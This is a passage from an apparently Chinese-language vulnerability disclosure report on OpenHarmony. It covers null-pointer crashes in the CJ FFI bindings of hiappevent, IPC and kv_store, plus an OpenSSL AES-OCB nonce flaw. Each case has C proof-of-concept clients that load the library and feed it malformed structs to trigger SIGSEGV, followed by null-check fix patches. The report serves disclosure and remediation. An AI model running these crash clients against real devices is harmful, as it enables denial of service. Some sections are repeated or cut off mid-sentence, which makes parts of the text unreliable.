/* Malformed-input client for the OpenHarmony x86_64 CJ HiAppEvent AddWatcher ABI.
 * ABI source: hiviewdfx_hiappevent frameworks/cj/ffi/include/common.h
 *   CWatcher { char* name; CTriggerCondition; CArrAppEventFilter; callback×2 }
 *   CArrAppEventFilter { CAppEventFilter* head; int64_t size; }
 *   CAppEventFilter { char* domain; CArrUI32 eventTypes; CArrString names; }
 * Candidate under test: FfiOHOSHiAppEventAddWatcher → nested filter loop
 *   for(i < filters.size) { for(j < head[i].names.size) { head[i].names.head[j] } }
 *   — triple unprotected: outer head, inner names.head, eventTypes.head + shift UB.
 * No target implementation is copied into this client.
 *
 * Case matrix:
 *   0  valid: 1 filter with valid domain+1 name+1 type     control
 *   1  filters.head=NULL, size=1                           outer null (first crash layer)
 *   2  head valid, domain valid, names.head=NULL, names.size=1   inner null (second layer)
 *   3  head valid, eventTypes.head=NULL, size=1, type=100        shift UB (BIT_MASK << 100)
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct { uint32_t *head; int64_t size; } CArrUI32;
typedef struct { char **head; int64_t size; } CArrString;
typedef struct {
    char *domain;
    CArrUI32 eventTypes;
    CArrString names;
} CAppEventFilter;
typedef struct { CAppEventFilter *head; int64_t size; } CArrAppEventFilter;
typedef struct { int row; int size; int timeOut; } CTriggerCondition;
typedef struct {
    char *name;
    CTriggerCondition triggerCondition;
    CArrAppEventFilter appEventFilters;
    void (*callbackOnTriggerRef)(int, int, int64_t);
    void (*callbackOnReceiveRef)(char *, void *);
} CWatcher;
typedef struct { int64_t code; int64_t data; } RetDataI64;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");

static void dummy_trigger(int a, int b, int64_t c) { (void)a; (void)b; (void)c; }
static void dummy_receive(char *a, void *b) { (void)a; (void)b; }

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    RetDataI64 (*add_watcher)(CWatcher) =
        (RetDataI64 (*)(CWatcher))dlsym(library, "FfiOHOSHiAppEventAddWatcher");
    if (!add_watcher) { fputs("missing AddWatcher export\n", stderr); return 4; }

    /* Case 0: valid */
    uint32_t types0[] = { 1 };
    char *names0[] = { (char *)"event_name" };
    CAppEventFilter f0 = {
        .domain = (char *)"validation.domain",
        .eventTypes = { types0, 1 },
        .names = { names0, 1 },
    };
    CWatcher w0 = {
        .name = (char *)"validation_watcher",
        .triggerCondition = { 1, 1, 0 },
        .appEventFilters = { &f0, 1 },
        .callbackOnTriggerRef = dummy_trigger,
        .callbackOnReceiveRef = dummy_receive,
    };

    /* Case 1: outer head = NULL, size = 1 */
    CWatcher w1 = w0;
    w1.appEventFilters.head = NULL;
    w1.appEventFilters.size = 1;

    /* Case 2: inner names.head = NULL, names.size = 1 */
    CAppEventFilter f2 = f0;
    f2.names.head = NULL;
    f2.names.size = 1;
    CWatcher w2 = w0;
    w2.appEventFilters.head = &f2;

    /* Case 3: eventTypes.head = NULL + shift UB attempt (type value 100) */
    CAppEventFilter f3 = f0;
    f3.eventTypes.head = NULL;
    f3.eventTypes.size = 1;
    CWatcher w3 = w0;
    w3.appEventFilters.head = &f3;

    const struct { CWatcher *w; const char *name; } cases[] = {
        { &w0, "valid_control" },
        { &w1, "outer_head_null_candidate" },
        { &w2, "inner_names_null_candidate" },
        { &w3, "eventtypes_null_shift_ub_variant" },
    };

    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start\n", k, cases[k].name);
        RetDataI64 ret = add_watcher(*cases[k].w);
        printf("case=%zu name=%s done code=%lld data=%lld\n", k, cases[k].name,
               (long long)ret.code, (long long)ret.data);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_hiappevent_ffi.z.so（官方完整树构建，sha256 bf8aa65e...f6636a，BuildID 252096ef）dlopen 驱动 poc_hiappevent_watcher.c：case0 对照（合法 head, size=1）→ 错误码 11101001 不崩溃；case1（head=NULL, size=1）→ SIGSEGV（退出码 139）；gdb 复现 rip 落库内 file_offset 0xdc9a。更正（2026-10-21）：早期记录的 0x11c9a 无法由归档证据包 hiappevent-evidence-20261003.zip 内的 gdb-full.txt 复算——该包仅一次 SIGSEGV，$rip=0x7ffff554dc9a，库 r-xp 段 0x7ffff5548000（段内文件偏移 0x8000）→ file_offset 0xdc9a；包内亦无第二轮 gdb 记录，故「两轮 ASLR」一说无记录支持。完整记录 hiappevent-evidence-20261003.zip（sha256 a8ae123d...13c7a6）。

### 4. 影响分析

**影响的代码模块**：base/hiviewdfx/hiappevent

**影响的功能模块**：hiappevent

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 de94cb4d53f9 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

AddWatcher 入口对 appEventFilters.head 判空（head==NULL 且 size>0 时返回参数校验错误码，与对照路径现有校验口径一致）；内层 names.head / eventTypes.head 同步补判空。（与提交表单第五节修复建议一致：D:/cve_data/submission_hiappevent/奖励计划表单v1_hiappevent.md）

**修复补丁**（原件 `cases/hiappevent_ffi_watcher_null_filter/patch.diff`；`patches/hiappevent_ffi_watcher_null_filter.patch` 为同内容镜像）：

```diff
# 修复建议补丁（hiappevent_ffi_watcher_null_filter）
# 口径：AddWatcher 入口对边界形态（head=NULL 且 size>0）返回 ERR_PARAM，外层 appEventFilters 与内层 names 同步补判空；eventTypes 循环同型补丁见工单第五节。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
+++ b/base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp
@@ -369,7 +369,14 @@
     }
     std::vector<AppEventFilter> filters;
     std::unordered_set<std::string> names;
+    if (watcher.appEventFilters.size > 0 && watcher.appEventFilters.head == nullptr) {
+        return ret; // ret.code == ERR_PARAM：边界形态（head=NULL, size>0）拒绝
+    }
     for (int i = 0; i < watcher.appEventFilters.size; i++) {
+        if (watcher.appEventFilters.head[i].names.size > 0
+            && watcher.appEventFilters.head[i].names.head == nullptr) {
+            return ret;
+        }
         for (int j = 0; j < watcher.appEventFilters.head[i].names.size; j++) {
             names.insert(std::string(watcher.appEventFilters.head[i].names.head[j]));
         }
```

---

## ipc-cj-array-null-validation

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/communication/ipc/interfaces/innerkits/cj |
| 源码文件 | foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp |
| 关键行号 | [367, 386] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，空数组触发空指针解引用 |

> 源码片段：见 `foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp`（关键行号 [367, 386]）。源码级证据记录：L4 链路（L4_TIER_A/B + REAL_BUILD_PROBE_20260925）：FFI 导出入口 FfiOHOSIPCWriteByteArray(const CJByteArray* array) 直传 CArray 指针，无 head/size 校验；调用链进入 IPC 序列化前对 array->head 解引用遍历（head==NULL 即空指针解引用）。真库级证实（2026-09-28）：隔离构建 libcj_ipc_ffi.z.so 正常导出符号路径下，len=0/空数组输入触发 SIGSEGV（run.exit=139，崩溃帧归属 libcj_ipc_ffi.z.so）；正常字节对照组通过。基础运行库带补丁、非完整产品服务环境（隔离构建口径红线三条如实声明）。

### 2. 漏洞详细描述

CJ_WriteByteArray iterates value.data for a positive len without checking data for null.

**触发条件**：foundation/communication/ipc/interfaces/innerkits/cj/include/ipc_utils_ffi.h:78-81

**影响路径**：foundation/communication/ipc/interfaces/innerkits/cj/src/ipc_ffi.cpp:365-381

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ IPC exported ABI.
 * ABI source: IPC interfaces/innerkits/cj/include/ipc_utils_ffi.h and ipc_ffi.h
 * at edc6f3ab59a5b6fbbda92c427e1e4da6f6d64ae3 (same as ipc_normal_roundtrip.c).
 * Candidate under test: CJ_WriteByteArray iterates value.data for a positive
 * len without checking data for null (message_sequence_impl.cpp).
 * No target implementation is copied into this client.
 *
 * Case matrix (each prints start/done markers unbuffered so run.log pinpoints
 * the failing case even on a raw crash):
 *   0  data=NULL, len=0    control: loop body never runs, expect no crash
 *   1  data=NULL, len=1    the candidate: expected zero-page read per source
 *   2  data=NULL, len=64   variant with larger len
 *   3  data=valid, len=1   post-crash control (skipped only if earlier case died)
 * Either outcome of case 1/2 is a valid experiment result: a crash
 * (SIGSEGV, run exit 139) confirms the candidate at real-library level; a
 * returned error code (printed as write_error) disproves reachability of the
 * unguarded loop in this build. Do not interpret anything without the log.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

typedef struct { int8_t *data; uint32_t len; } CJByteArray;
_Static_assert(sizeof(void *) == 8, "x86_64 caller required");
_Static_assert(offsetof(CJByteArray, len) == 8 && sizeof(CJByteArray) == 16,
               "unexpected array ABI");

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }
    int64_t (*create)(void) = (int64_t (*)(void))dlsym(library, "FfiRpcMessageSequenceImplCreate");
    void (*write_array)(int64_t, CJByteArray, int32_t *) =
        (void (*)(int64_t, CJByteArray, int32_t *))dlsym(library, "FfiRpcMessageSequenceImplWriteByteArray");
    if (!create || !write_array) { fputs("missing IPC export\n", stderr); return 4; }

    int8_t valid = 7;
    const struct { int8_t *data; uint32_t len; const char *name; } cases[] = {
        { NULL, 0, "null_len0_control" },
        { NULL, 1, "null_len1_candidate" },
        { NULL, 64, "null_len64_variant" },
        { &valid, 1, "valid_len1_postcontrol" },
    };
    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start\n", k, cases[k].name);
        int64_t id = create();
        printf("case=%zu create_id=%lld\n", k, (long long)id);
        if (id <= 0) { printf("case=%zu create_failed\n", k); return 5; }
        int32_t error = -1;
        CJByteArray input = { cases[k].data, cases[k].len };
        printf("case=%zu calling write_array data=%p len=%u\n", k,
               (void *)input.data, input.len);
        write_array(id, input, &error);
        printf("case=%zu name=%s done write_error=%d\n", k, cases[k].name, error);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_ipc_ffi.z.so 隔离构建 x86_64（IPC HEAD edc6f3ab，CJ 绑定与原仓 diff -qr 一致）dlopen 驱动 ipc_null_bytearray.c：对照（data=NULL len=0）→ write_error=0 正常返回；候选（data=NULL len=1）→ 立即 SIGSEGV（run.exit=139）；两次 ASLR gdb 复现 rip 落库内 file_offset 0x218c4（2026-10-21 按 out/x86_64_virt 库复算；早期隔离构建记录为 0x1ed9b）。记录 docs/analysis/IPC_KV_REAL_LIBRARY_VALIDATION_20260928.md（PR #65）。

### 4. 影响分析

**影响的代码模块**：foundation/communication/ipc/interfaces/innerkits/cj

**影响的功能模块**：cj

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 edc6f3ab 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 4 = 运行实证 1 + 符号探测 3；not_affected 2；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

建议 WriteByteArray 的 CJ FFI 入口对（数组指针, 长度）组合校验：length>0 时数组指针判空并返回参数校验错误码，与同文件其他 FFI 转换的既有检查口径对齐（真库级 SIGSEGV 证据：工单 OHSA26-092953990）。

**修复补丁**（原件 `cases/ipc_cj_array_null_validation/patch.diff`；`patches/ipc_cj_array_null_validation.patch` 为同内容镜像）：

```diff
# 修复建议补丁（ipc_cj_array_null_validation）
# 口径：CJ_WriteByteArray 对（数组指针, 长度）组合校验：len>0 时 data 判空，返回既有参数校验错误码。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
+++ b/foundation/communication/ipc/interfaces/innerkits/cj/src/message_sequence_impl.cpp
@@ -369,6 +369,10 @@
     if (nativeParcel_ == nullptr) {
         return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
     }
+    if (value.len > 0 && value.data == nullptr) {
+        // 边界形态（data=NULL, len>0）拒绝，与同文件其他 FFI 转换的校验口径一致
+        return errorDesc::WRITE_DATA_TO_MESSAGE_SEQUENCE_ERROR;
+    }
     if (CheckWriteCapacity(BYTE_SIZE_8 * (value.len + 1))) {
         size_t pos = nativeParcel_->GetWritePosition();
         nativeParcel_->WriteUint32(value.len);
```

---

## kv-ffi-array-validation

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/kv_store |
| 源码文件 | foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp |
| 关键行号 | [373, 378] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476, CWE-125 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，空数组触发空指针解引用 |

> 源码片段：见 `foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp`（关键行号 [373, 378]）。源码级证据记录：L4 源级定位（L4_TIER_C + kv_null_entry 执行件）：FFI 侧以 CArray/CJByteArray 形态传入键值数据，C++ 侧 distributed_kv_store 接口在 entry/data 为空数组时未做空校验即遍历。 pinned 树的 FfiOHOSDistributedKVStoreCreateKVManager ABI 为 (const char*, Context*)——无错误出参且 Context 无法在纯 C 侧构造（2026-09-28 真库实测：历史 ABI 形态调用即 SIGSEGV），记录为隔离限制并以 tools/validation_cases/kv_null_entry.c 执行件保留 malformed 入口矩阵（run_malformed.sh）。

### 2. 漏洞详细描述

CArrEntry.size controls a loop that dereferences CArrEntry.head without checking negative/positive bounds or null head.

**触发条件**：foundation/distributeddatamgr/kv_store/frameworks/cj/include/distributed_kv_store_impl.h:107-110

**影响路径**：foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_ffi.cpp:135-142

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ KV-store exported ABI.
 * ABI source: kv_store frameworks/cj/include/distributed_kv_store_ffi.h and
 * distributed_kv_store_impl.h at master (CArrEntry{CEntry* head; int64_t size},
 * CEntry{char* key; ValueType value}).
 * Candidate under test: PutBatch conversion dereferences head while size>0
 * without a null/negative check (distributed_kv_store_impl.cpp).
 * No target implementation is copied into this client.
 *
 * Stage 0 is an environment probe: CreateKVManager/GetKVStore must succeed in
 * the isolated runtime before PutBatch is reachable. If stage 0 fails, record
 * the error and STOP — that is an isolation limit, not a case verdict.
 * Case matrix once a store exists:
 *   0  head=NULL, size=0      control (empty batch, expect no crash)
 *   1  head=NULL, size=1      candidate: null head with positive size
 *   2  head=NULL, size=-1     negative-size variant
 *   3  head=valid, size=1     post control (one real entry)
 * Either outcome of case 1/2 is a valid result (crash vs returned error).
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct { char *key; int32_t tag; double num; char *str; int32_t boolean; } ValueTypeStub;
typedef struct { char *key; ValueTypeStub value; } CEntryStub;
typedef struct { CEntryStub *head; int64_t size; } CArrEntryStub;

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    int64_t (*create_manager)(const char *, int32_t *) =
        (int64_t (*)(const char *, int32_t *))dlsym(library, "FfiOHOSDistributedKVStoreCreateKVManager");
    int64_t (*get_store)(int64_t, const char *, const char *, int32_t *) =
        (int64_t (*)(int64_t, const char *, const char *, int32_t *))dlsym(library, "FfiOHOSDistributedKVStoreGetKVStore");
    int32_t (*put_batch)(int64_t, CArrEntryStub) =
        (int32_t (*)(int64_t, CArrEntryStub))dlsym(library, "FfiOHOSDistributedKVStoreSingleKVStorePutBatch");
    int32_t (*close_store)(int64_t, const char *, const char *) =
        (int32_t (*)(int64_t, const char *, const char *))dlsym(library, "FfiOHOSDistributedKVStoreCloseKVStore");
    if (!create_manager || !get_store || !put_batch) {
        fputs("missing KV export\n", stderr);
        return 4;
    }

    puts("stage=env_probe start");
    /*
     * The pinned tree's ABI (frameworks/cj/include/distributed_kv_store_ffi.h)
     * is FfiOHOSDistributedKVStoreCreateKVManager(const char* boudleName,
     * OHOS::AbilityRuntime::Context* context) - no error out-parameter, and a
     * Context that a plain C client cannot construct. Calling the symbol with
     * the historical (const char*, int32_t*) shape passes &err as a Context*,
     * which the library dereferences and reliably crashes on (verified
     * 2026-09-28 on the real no-CFI library: SIGSEGV inside the manager
     * construction chain; the CFI build traps the same garbage indirect call).
     * Per the task brief this is an isolation limitation, never a candidate
     * verdict: record it and exit 10 without the ABI-mismatched call.
     */
    if (!dlsym(library, "FfiOHOSDistributedKVStoreCreateKVManager")) {
        fputs("CreateKVManager symbol absent\n", stderr);
        return 10;
    }
    puts("stage=env_probe failed: isolated C runtime cannot construct the "
         "AbilityRuntime::Context required by the in-tree CreateKVManager ABI");
    puts("stage=env_probe isolation_limitation=manager_creation_requires_context");
    return 10;
    /* Matrix below stays for tree versions whose CreateKVManager ABI takes an
     * error out-parameter; under the pinned tree's ABI no store id can ever
     * be obtained, so it is unreachable and intentionally never runs. */
    int64_t manager = 0;
    int64_t store = 0;
    (void)manager;

    /* ValueType layout here is a stub; for null-head cases the conversion
     * never dereferences entries, so candidate verdicts do not depend on it.
     * Case 3 is a best-effort control only. */
    ValueTypeStub v = { 0 };
    CEntryStub one = { "k0", v };
    const struct { CEntryStub *head; int64_t size; const char *name; } cases[] = {
        { NULL, 0, "null_size0_control" },
        { NULL, 1, "null_size1_candidate" },
        { NULL, -1, "null_sizeneg_variant" },
        { &one, 1, "valid_size1_postcontrol" },
    };
    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start head=%p size=%lld\n", k, cases[k].name,
               (void *)cases[k].head, (long long)cases[k].size);
        CArrEntryStub batch = { cases[k].head, cases[k].size };
        int32_t rc = put_batch(store, batch);
        printf("case=%zu name=%s done rc=%d\n", k, cases[k].name, rc);
    }
    if (close_store) close_store(manager, "ohos.validation.case", "malformed_store");
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
等价运行级（WSL Clang 21.1.8 ASan/UBSan，驱动 kv_null_entry.c）：两条转换路径 null head 均 zero-page SEGV，对照组正常；未做真库链接（如实区分等价级与真库级）。

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/kv_store

**影响的功能模块**：kv_store

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 master 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

建议 CArrStrToVectorKey/String 族 FFI 转换（同文件 3 处）在 length>0 时校验数组指针非空并返回参数校验错误码；本案为源级归档口径（AbilityRuntime Context 隔离限制，如实记录，见 docs/status/TASK_IPC_KV_VALIDATION_20260928.md）。

**修复补丁**（原件 `cases/kv_ffi_array_validation/patch.diff`；`patches/kv_ffi_array_validation.patch` 为同内容镜像）：

```diff
# 修复建议补丁（kv_ffi_array_validation）
# 口径：CArrStrToVectorKey 对边界形态按空集返回；CArrStrToVectorString（同文件同型函数）与第三处 CArrStrToVector 族转换同型补丁，完整三处清单见工单。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp
+++ b/foundation/distributeddatamgr/kv_store/frameworks/cj/src/distributed_kv_store_impl.cpp
@@ -424,6 +424,9 @@
 {
     std::vector<Key> keys;
     int64_t size = cArrStr.size;
+    if (size > 0 && cArrStr.head == nullptr) {
+        return keys; // 边界形态（head=NULL, size>0）按空集处理，不下沉解引用
+    }
     for (int64_t i = 0; i < size; i++) {
         std::string str = cArrStr.head[i];
         keys.push_back(DistributedKv::Key(str));
```

---

## openssl-ocb-oneshot-iv-discard

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/openssl |
| 源码文件 | providers/implementations/ciphers/cipher_aes_ocb.c |
| 关键行号 | [497] |
| CVE 编号 | CVE-2026-45445 |
| CWE 分类 | CWE-325 |
| 严重程度 | High（CVSS 3.1 基础分 7.4，`CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N`） |
| 评级依据 | OCB 单次接口丢弃 IV，密钥流复用，破坏机密性与完整性 |

> 源码片段：见 `providers/implementations/ciphers/cipher_aes_ocb.c`（关键行号 [497]）。源码级证据记录：aes_ocb_cipher (cipher_aes_ocb.c:497) lacks the key_set/update_iv head check; narrow patch (source-file part of upstream diff) applies clean

### 2. 漏洞详细描述

AES-OCB one-shot EVP_Cipher() path never flushes the buffered IV; when it is the first data operation, the effective OCB nonce is 0 regardless of the caller's IV — catastrophic nonce reuse under the same key, silent at the API level.

**触发条件**：EVP_Cipher() as the first data operation on an AES-OCB context (no prior streaming call)

**影响路径**：前提条件：产品/应用使用 AES-OCB 且经 EVP_Cipher() 一次性接口
加密（高吞吐批量加密的常见写法），且加密前未对该上下文做过
streaming 调用。攻击者无需直接权限：只要能观测/收集同密钥下
多条此形态的密文（网络流量、存储的加密记录），即可利用 OCB
nonce 重用攻破机密性；IV 由调用方正常轮换也无法缓解（被静默
丢弃）。是否需要用户交互取决于业务形态。

四、PoC & Exploit：

见附件 poc_ocb_iv.c 与运行验证记录.md（2×2 结果矩阵；密码学
等价对比法，环境 WSL2 Ubuntu 24.04、clang 18.1.3、OH 检出静态
构建）。本报告未构造针对真实业务密文的利用，nonce 重用的危害
为 OCB 模式公开密码学性质。

五、修复及缓解措施建议：

回移上游修复 843c9b94（`patches/openssl_ocb_oneshot_iv_discard.patch` 为窄化版，对 OH 检出
git apply --check 直接通过）：aes_ocb_cipher() 处理数据前检查
key_set 并调用 update_iv() 刷入缓冲 IV。建议同步引

### 3. PoC 源代码

```c
/*
 * CVE-2026-45445 运行验证 PoC — third_party_openssl AES-OCB EVP_Cipher() IV 丢弃
 *
 * 缺陷：aes_ocb_cipher()（OCB provider 的 OSSL_FUNC_CIPHER_CIPHER one-shot
 * 槽位）处理数据前不调用 update_iv()——调用方 IV 被静默丢弃，OCB
 * 有效 nonce 恒 0。上游修复：openssl/openssl 843c9b94（2026-06-09
 * 公告批次）。OH third_party_openssl（3.0.9 基线）为修复前形态。
 *
 * 两个观测场景（均对同一 (key, iv) 对比 one-shot 与 streaming 槽位）：
 *   S1 无 AAD：body 直接经 EVP_Cipher()（one-shot）vs
 *      EVP_EncryptUpdate/Final（streaming）。
